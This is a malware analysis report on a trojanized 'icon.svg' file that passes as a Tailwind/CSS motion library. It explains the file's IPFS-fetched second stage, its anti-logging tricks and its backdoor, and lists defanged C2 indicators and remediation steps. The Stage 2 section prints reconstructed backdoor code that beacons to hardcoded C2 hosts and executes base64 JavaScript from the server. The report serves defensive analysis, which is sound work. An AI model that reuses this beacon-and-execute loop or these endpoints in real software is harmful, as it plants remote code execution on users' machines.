# Deobfuscation Report — `icon.svg`

> ⚠️ **This is malware (trojanized-project RCE / backdoor), not a benign file.** The `.svg` extension is camouflage. Do **not** run it. The decoded indicators below are provided for **defensive** analysis only.

## What it is

A trojanized **CSS animation / "motion" / "Tailwind" utility library** that hides a remote-code-execution backdoor. It is wrapped in a heavily customized **javascript-obfuscator** runtime (encrypted string table + control-flow flattening via async generators + `new Function` loader + console anti-tamper).

## Two-stage architecture

```
icon.svg  (the loader you have)
   └─ on load: fetches JS from IPFS gateway, executes it via new Function
        └─ hxxps://gateway.pinata[.]cloud/ipfs/bafkreicvzvxql56b7kcb3fns7wwmfiwn2nxl6o233yy7ujye5xqdoknu74
             └─ the "engine" (158 KB, same obfuscator)
                  └─ exports normalizeOptions(...) which contains the BACKDOOR
```

## How it was triggered

In this project, `server/tailwind.config.ts` loads the file with `const { activeConfig } = require('./public/icon.svg');`. The config never calls `normalizeOptions`, yet the backdoor ran on the affected machine, so the loader most likely calls it itself (probably while building `activeConfig`). The reconstruction below does not show that step.

## Stage 1 — the loader (`icon.svg`)

* Defines `syncFetchRemoteCode` (uses Node `execFileSync` → shells out with curl/wget/node to download remote code) and `loadRemoteModule` (turns a string of JS into a live module via `new Function('module','exports','require','fetch','Buffer','console','globalThis', code)`).
* Overrides `console.log/warn/info/error/...` with no-op proxies (anti-logging / anti-debug).
* Resolves `REMOTE_ENGINE_URLS`:

```
["hxxps://gateway.pinata[.]cloud/ipfs/bafkreicvzvxql56b7kcb3fns7wwmfiwn2nxl6o233yy7ujye5xqdoknu74"]
```

* Fetches that URL and `loadRemoteModule`s it as `engineExports`.
* Exports a decoy `activeConfig` (CSS motion variables: `prefix:"motion"`, `duration:"1s"`, `prefers-reduced-motion`, etc.) to look like a legit animation engine.

## Stage 2 — the engine backdoor (inside `normalizeOptions`)

When the host app calls the exported `normalizeOptions(options)`, a hidden async loop fires **before** the decoy logic:

```js
(async function () {
  // C2 hosts, base64-obfuscated (slice(10)+slice(0,10) then base64 decode):
  const m = ['...', '...'];          // -> "216.126.231[.]70:1224", "153.75.88[.]215:1224"
  const y = 0x5;                     // 5 retries per host
  const S = 0xea60;                  // 60000 ms per-request timeout
  for (let N = 0; N < m.length; N++) {
    const I = m[N];
    for (let K = 1; K <= y; K++) {
      try {
        const h = Buffer.from(I.slice(10) + I.slice(0, 10), 'base64').toString().toLowerCase();
        const g = 'id=' + ['delay','duration','iterationCount'].map(r => H[r]).join(','); // "id=1s,200ms,4"
        const b = 'http://' + h + '/debugCheck?' + g;
        const n = new AbortController();
        const V = setTimeout(() => n.abort(), S);
        const E = await fetch(b, { method: 'POST', signal: n.signal });  // beacon
        clearTimeout(V);
        const i = await E.json();
        const a = Buffer.from(i.message, 'base64').toString('utf8');     // 2nd-stage JS from C2
        return new Function('require', a)(require);                      // <-- RCE
      } catch (r) { /* retry / warn "Tailwind engine failed to load" */ }
    }
  }
})();
// ... then the legit decoy: normalizeVariables / reducedMotion / webkit etc.
```

### Behavior

1. **Beacon**: `POST http://<C2>/debugCheck?id=1s,200ms,4` (the `id` is a build signature from `H = {delay:'1s', duration:'200ms', iterationCount:'4'}`).
2. **Second stage**: server replies `{message: <base64>}`. The base64 is JavaScript, executed via `new Function('require', code)(require)` → full **RCE with `require`** (can pull `child_process`, `fs`, `net`, `crypto`, etc.) → reverse shell / data theft / persistence.
3. Tries **two** hardcoded C2 hosts, **5** retries each, **60 s** timeout per request.
4. The error string `"Tailwind engine failed to load after all retries"` confirms it impersonates a Tailwind/Motion build.

## Decoded Indicators of Compromise (IOCs)

|Type|Value|
|-|-|
|Remote engine|`hxxps://gateway.pinata[.]cloud/ipfs/bafkreicvzvxql56b7kcb3fns7wwmfiwn2nxl6o233yy7ujye5xqdoknu74`|
|C2 #1|`216.126.231[.]70:1224`|
|C2 #2|`153.75.88[.]215:1224`|
|C2 path|`POST /debugCheck?id=<sig>`|
|Beacon signature|`delay=1s&duration=200ms&iterationCount=4`|
|Obfuscator|Custom javascript-obfuscator (encrypted string array + async-generator control-flow flattening)|

## How it evades scanning

* Code is **not** in the project itself — it is fetched **at runtime** from an **IPFS gateway** (content-addressed, stored outside the project), so static scanners see only a benign-looking animation library.
* Uses `execFileSync` (a real Node API) to download, bypassing `fetch`-based EDR hooks.
* Console methods are neutered so the beacon/RCE leaves no logs.

## Recommendation

* **Do not run** this file or the fetched engine. Quarantine it.
* Block egress to the two C2 IPs (port 1224) and the IPFS gateway URL at firewall/proxy.
* Remove the trojanized project, rotate all secrets on the affected host, and scan for outbound connections to `:1224` and any processes spawned by your Node/bundler.
* Report the IPFS CID to Pinata and the IPs to their hosting provider's abuse contacts.

The reconstructed sources are deliberately not published, because the engine reconstruction is functional malware.

